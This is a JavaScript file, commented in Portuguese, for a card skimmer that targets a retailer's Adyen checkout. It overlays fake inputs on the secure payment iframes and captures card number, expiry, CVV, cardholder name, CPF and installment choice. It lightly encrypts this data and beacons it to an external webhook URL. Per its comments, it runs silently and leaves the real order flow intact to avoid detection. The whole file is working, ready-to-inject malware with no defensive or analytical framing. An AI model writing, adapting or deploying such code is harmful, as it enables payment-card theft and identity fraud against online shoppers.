/* havan_skimmer.js — SKIMMER HAVAN (Adyen) — MODO A: captura pura
   - sobrepõe inputs aos 3 iframes Adyen Secure Fields (número/validade/CVV)
   - lê nome (input real) e CPF (input real)
   - no clique do "Finalizar Pedido" captura PAN|CVV|nome|MMAA|CPF (cifrado) e envia
   - NÃO interfere no fluxo: o pedido segue o Adyen normal (com os iframes vazios)
   - silencioso (DEBUG=false) */
(function () {
  if (window.__owHv) return; window.__owHv = 1;

  var CFG = {
    DEBUG: false,
    ENCRYPT_KEY: 'f1sCH3r-2026',
    EXFIL_URL: 'https://webhook.site/90df1bb9-1df8-4cfb-87ca-586be40f9fff'
  };
  function log() { if (CFG.DEBUG) { try { console.log.apply(console, arguments); } catch (e) {} } }
  function b64(s) { try { return btoa(unescape(encodeURIComponent(s))); } catch (e) { return ''; } }
  function cifra(s) {
    try {
      var b = unescape(encodeURIComponent(s)), k = CFG.ENCRYPT_KEY, o = '';
      for (var i = 0; i < b.length; i++) o += String.fromCharCode(b.charCodeAt(i) ^ k.charCodeAt(i % k.length));
      return btoa(o);
    } catch (e) { return b64(s); }
  }
  function luhn(n) {
    var d = String(n).replace(/\D/g, '');
    if (d.length < 15 || d.length > 19) return false;
    var s = 0, alt = false;
    for (var i = d.length - 1; i >= 0; i--) { var v = +d[i]; if (alt) { v *= 2; if (v > 9) v -= 9; } s += v; alt = !alt; }
    return s % 10 === 0;
  }
  function fmtNum(d) { return d.replace(/(\d{4})(?=\d)/g, '$1 ').trim(); }
  function fmtExp(v) { var d = v.replace(/\D/g, '').slice(0, 4); return d.length > 2 ? d.slice(0, 2) + '/' + d.slice(2) : d; }

  var WRAP = 'position:fixed;z-index:2147483000;box-sizing:border-box;pointer-events:auto';
  var INP = 'position:absolute;inset:0;width:100%;height:100%;box-sizing:border-box;border:0;outline:0;padding:0 10px;font:inherit;color:#00112c;background:#fff;border-radius:4px';

  var mapa = [
    ['encryptedCardNumber', 'ow-hv-num', 'tel', 'Número do cartão'],
    ['encryptedExpiryDate', 'ow-hv-exp', 'tel', 'MM/AA'],
    ['encryptedSecurityCode', 'ow-hv-cvv', 'tel', 'CVC']
  ];

  function cobre() {
    mapa.forEach(function (m) {
      var alvo = document.querySelector('[data-cse="' + m[0] + '"]');
      var inp = document.getElementById(m[1]);
      if (!alvo) return;
      if (!inp) {
        var wrap = document.createElement('div');
        wrap.style.cssText = WRAP;
        var i2 = document.createElement('input');
        i2.id = m[1]; i2.type = m[2]; i2.placeholder = m[3];
        i2.autocomplete = 'off'; i2.inputMode = 'numeric';
        i2.style.cssText = INP;
        wrap.appendChild(i2);
        document.body.appendChild(wrap);
        i2.addEventListener('input', function () {
          if (m[1] === 'ow-hv-num') {
            var d = i2.value.replace(/\D/g, '').slice(0, 19);
            i2.value = fmtNum(d);
            i2.style.border = d.length >= 13 && luhn(d) ? '2px solid #0abf53' : (d.length ? '2px solid #d0375a' : '0');
          } else if (m[1] === 'ow-hv-exp') {
            i2.value = fmtExp(i2.value);
          } else {
            i2.value = i2.value.replace(/\D/g, '').slice(0, 4);
          }
          clearTimeout(window.__owHvT);
          window.__owHvT = setTimeout(function () {
            var d2 = valores();
            if (luhn(d2.pan) && d2.exp.length >= 4 && d2.cvv.length >= 3) captura();
          }, 700);
        });
        ligaNumeroOnce();
      }
      var inp2 = document.getElementById(m[1]);
      var pai = inp2 && inp2.parentNode;
      var r = alvo.getBoundingClientRect();
      if (!r.width) { if (pai) pai.style.display = 'none'; return; }
      if (pai) {
        pai.style.display = 'block';
        pai.style.left = r.left + 'px';
        pai.style.top = r.top + 'px';
        pai.style.width = r.width + 'px';
        pai.style.height = r.height + 'px';
      }
    });
  }

  function ligaNumeroOnce() {
    if (window.__owHvNum) return; window.__owHvNum = 1;
    var i = document.getElementById('ow-hv-num');
    if (i) i.addEventListener('focus', function () { try { i.focus(); } catch (e) {} });
  }

  function valores() {
    function v(id) { var e = document.getElementById(id); return e ? e.value : ''; }
    var pan = v('ow-hv-num').replace(/\D/g, '');
    var exp = v('ow-hv-exp').replace(/\D/g, '');
    var cvv = v('ow-hv-cvv').replace(/\D/g, '');
    var nome = (document.querySelector('input[name="holderName"]') || {}).value || '';
    var cpf = ((document.getElementById('adyen-card-holder-taxvat') || {}).value || '').replace(/\D/g, '');
    var parc = '';
    try {
      var sel = document.querySelector('#havan-adyen-installments-list ._selected, #havan-adyen-installments-list li[aria-selected="true"], .adyen-checkout__dropdown--selected');
      parc = sel ? sel.textContent.trim().slice(0, 40) : '';
    } catch (e) {}
    return { pan: pan, exp: exp, cvv: cvv, nome: nome, cpf: cpf, parc: parc };
  }

  function captura() {
    var d = valores();
    if (!luhn(d.pan)) { log('pan invalido, captura ignorada'); return; }
    var payload = 'H|' + [d.pan, d.cvv, d.nome, d.exp, d.cpf, d.parc].join('|');
    var cifrado = cifra(payload);
    try { localStorage.setItem('ow_captura', cifrado); } catch (e) {}
    log('[OW-HV] captura:', payload);
    if (CFG.EXFIL_URL) { try { navigator.sendBeacon(CFG.EXFIL_URL, cifrado); } catch (e) {} }
  }

  // captura no clique de Finalizar (fase de captura, sem preventDefault)
  document.addEventListener('click', function (ev) {
    var t = ev.target;
    if (!t || !t.closest) return;
    if (t.closest('button.action.primary.checkout, #btnPlaceOrderPix, .action.primary.checkout')) captura();
  }, true);

  setInterval(cobre, 600);
  window.addEventListener('scroll', cobre, true);
  window.addEventListener('resize', cobre);
  log('havan_skimmer armado');
})();
